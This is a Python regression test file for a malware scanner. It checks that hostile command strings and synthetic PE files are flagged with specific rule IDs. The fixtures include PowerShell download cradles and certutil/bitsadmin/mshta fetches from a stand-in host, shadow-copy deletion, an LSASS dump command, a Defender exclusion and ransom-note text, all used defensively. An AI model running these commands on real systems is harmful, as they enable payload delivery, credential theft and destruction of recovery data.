"""Synthetic detection regression set.

Every fixture is inert text or an in-memory PE with suspicious strings.  The
goal is to keep real detection working while false-positive tuning changes
scores and context rules.
"""

from __future__ import annotations

import tempfile
import unittest
from pathlib import Path

from aegis.config import Settings
from aegis.db import Storage
from aegis.scanner import ScanOptions, Scanner
from aegis.signatures import SignatureStore
from tests.helpers import build_pe

# file name -> (content, expected rule id)
TEXT_SAMPLES = {
    "encoded_powershell.txt": (
        "powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQA=",
        "AEG-CMD-001",
    ),
    "hidden_powershell.txt": (
        "powershell.exe -WindowStyle Hidden -Command whoami",
        "AEG-CMD-002",
    ),
    "download_cradle.txt": (
        "powershell.exe -c \"IEX (New-Object Net.WebClient)"
        ".DownloadString('http://example.invalid/stage2.ps1')\"",
        "AEG-CMD-003",
    ),
    "certutil_decode.txt": (
        "certutil.exe -urlcache -split -f http://example.invalid/a.exe a.exe",
        "AEG-CMD-004",
    ),
    "bits_job.txt": (
        "bitsadmin /transfer update /download http://example.invalid/a.exe C:\\Temp\\a.exe",
        "AEG-CMD-005",
    ),
    "mshta_remote.txt": (
        "mshta.exe https://example.invalid/payload.hta",
        "AEG-CMD-006",
    ),
    "regsvr32_scrobj.txt": (
        "regsvr32.exe /s /u /i:https://example.invalid/a.sct scrobj.dll",
        "AEG-CMD-007",
    ),
    "rundll32_remote.txt": (
        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\"",
        "AEG-CMD-008",
    ),
    "wmi_process.txt": (
        "wmic.exe process call create \"cmd.exe /c calc\"",
        "AEG-CMD-009",
    ),
    "scheduled_task.txt": (
        "schtasks.exe /create /tn Updater /tr C:\\Temp\\a.exe /sc onlogon",
        "AEG-CMD-010",
    ),
    "amsi_bypass.txt": (
        "LoadLibrary amsi.dll and patch AmsiScanBuffer in memory",
        "AEG-CMD-013",
    ),
    "defender_exclusion.txt": (
        "Add-MpPreference -ExclusionPath C:\\Temp",
        "AEG-CMD-014",
    ),
    "shadow_copy_delete.txt": (
        "vssadmin.exe delete shadows /all /quiet",
        "AEG-CMD-017",
    ),
    "recovery_disable.txt": (
        "bcdedit.exe /set {default} recoveryenabled No",
        "AEG-CMD-018",
    ),
    "lsass_dump.txt": (
        "procdump.exe -ma lsass.exe C:\\Temp\\lsass.dmp",
        "AEG-CRED-002",
    ),
    "discord_webhook.txt": (
        "https://discord.com/api/webhooks/123456789/synthetic-token",
        "AEG-NET-002",
    ),
    "ransom_note.txt": (
        "Your files have been encrypted. Read README_FOR_DECRYPT.txt",
        "AEG-RANS-001",
    ),
    "onion_address.txt": (
        "Payment portal: http://abcdefghijklmnop.onion/pay",
        "AEG-RANS-002",
    ),
    "reflective_load.txt": (
        "VirtualAlloc then LoadLibrary then GetProcAddress",
        "AEG-SCR-001",
    ),
    "reverse_shell.txt": (
        "socket connect 10.0.0.1 4444 cmd.exe",
        "AEG-SCR-002",
    ),
}


class DetectionRegressionTests(unittest.TestCase):
    def setUp(self) -> None:
        self._temp = tempfile.TemporaryDirectory()
        self.root = Path(self._temp.name)
        self.storage = Storage(self.root / "detections.db")
        self.scanner = Scanner(self.storage, SignatureStore())
        self.options = ScanOptions.from_settings(
            Settings(), use_cache=False, auto_quarantine=False, scan_archives=False
        )

    def tearDown(self) -> None:
        self.storage.close()
        self._temp.cleanup()

    def test_text_samples_are_detected(self) -> None:
        for name, (content, expected) in TEXT_SAMPLES.items():
            with self.subTest(name=name, expected=expected):
                path = self.root / name
                path.write_text(content, encoding="utf-8")
                result = self.scanner.scan_file(str(path), self.options)
                ids = {finding.rule_id for finding in result.findings}
                self.assertIn(expected, ids)
                self.assertGreater(result.score, 0)

    def test_upx_packed_library_is_not_suspicious(self) -> None:
        # UPX produces W+X sections and high entropy by design; a bare packed
        # library must not reach the suspicious threshold on structure alone.
        data = build_pe(
            imports=True,
            section_name="UPX0",
            section_flags=0xE0000020,
            payload=b"\x90" * 64,
        )
        result = self.scanner.scan_bytes("legacy-plugin.dll", data, self.options)
        self.assertNotIn(result.verdict, ("malicious", "suspicious"))
        self.assertLess(result.score, 40)

    def test_upx_packed_malware_strings_still_detected(self) -> None:
        payload = b"vssadmin delete shadows /all /quiet\n"
        data = build_pe(
            imports=True,
            section_name="UPX0",
            section_flags=0xE0000020,
            payload=payload,
        )
        result = self.scanner.scan_bytes("packed-dropper.exe", data, self.options)
        ids = {finding.rule_id for finding in result.findings}
        self.assertIn("AEG-CMD-017", ids)
        self.assertEqual(result.verdict, "malicious")

    def test_synthetic_pe_structure_and_strings_are_detected(self) -> None:
        payload = (
            b"powershell.exe -w hidden -c \"IEX (New-Object Net.WebClient)"
            b".DownloadString('http://example.invalid/stage2.ps1')\"\n"
            b"vssadmin delete shadows /all /quiet\n"
        )
        data = build_pe(
            imports=False,
            section_name=".vlizer",
            section_flags=0xE0000020,
            payload=payload,
            timestamp=0,
        )
        result = self.scanner.scan_bytes("synthetic.exe", data, self.options)
        ids = {finding.rule_id for finding in result.findings}
        self.assertIn("HEUR-WX", ids)
        self.assertIn("HEUR-NO-IMPORTS", ids)
        self.assertIn("AEG-CMD-003", ids)
        self.assertIn("AEG-CMD-017", ids)
        self.assertEqual(result.verdict, "malicious")


if __name__ == "__main__":
    unittest.main()
